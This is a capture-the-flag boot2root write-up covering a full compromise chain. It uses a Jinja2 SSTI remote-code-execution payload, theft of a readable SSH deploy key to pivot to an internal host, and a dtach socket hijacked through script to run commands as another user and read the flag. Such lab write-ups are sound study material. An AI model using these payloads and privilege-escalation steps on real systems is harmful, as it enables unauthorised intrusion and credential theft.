## devlog (boot2root, medium) — full chain

Target: `entry` container (web on :8080) -> internal `pivot` -> `releng` ops console -> flag.
Flag rotates every 30 min (:00/:30); this value is from the **16:30–17:00 UTC** window.

### 1. SSTI -> RCE on `entry` (webapp)
`/preview` renders a user-supplied Jinja2 template server-side. Confirmed with `{{7*7}}`=49.
```
{{ lipsum.__globals__["os"].popen("id").read() }}
```
-> `uid=1000(webapp)`. entry IP = 10.201.17.3.

### 2. Loot deploy key -> SSH to pivot as devuser
`/opt/deploy/README.txt` + `notes_sync_ed25519` (private key, group-readable by webapp).
Pivot = 10.201.17.2 (reachable only from entry; every pivot command is proxied through the SSTI RCE running ssh on entry).
```
ssh -i /opt/deploy/notes_sync_ed25519 devuser@10.201.17.2   # uid=2001(devuser), groups ...,3000(dev)
```

### 3. `dev` group -> `releng` via dtach ops console
On pivot: `/run/opsconsole/ops.sock` is `srwxrwx--- releng dev`. devuser is in group `dev`, so can attach. Process list:
```
releng  dtach -n /run/opsconsole/ops.sock bash   # a root-started bash running AS releng, attached to the socket
```
`dtach -a` drives that releng bash but needs a TTY, so I used `script` to supply a pty and fed one command, writing output world-readable:
```
printf 'source /tmp/relcmd.sh\n' | script -qc 'dtach -a /run/opsconsole/ops.sock' /dev/null
```
`/tmp/relcmd.sh` (written by devuser) holds the releng-side command and `chmod 666`s its output file. Executes as **releng** (uid 2002).

### 4. Flag
releng has no sudo/cron, but the flag is in releng's own home (the "journal" owner — ties to the hint *"Rien ne se perd dans un journal"*):
```
-r-------- 1 releng releng 31 /home/releng/flag.txt
cat /home/releng/flag.txt
```
-> **NCTF{REDACTED}**

### Chain summary
Jinja2 SSTI (entry/webapp) -> deploy SSH key -> devuser@pivot -> `dev` group on `/run/opsconsole/ops.sock` dtach -> releng bash -> `/home/releng/flag.txt`.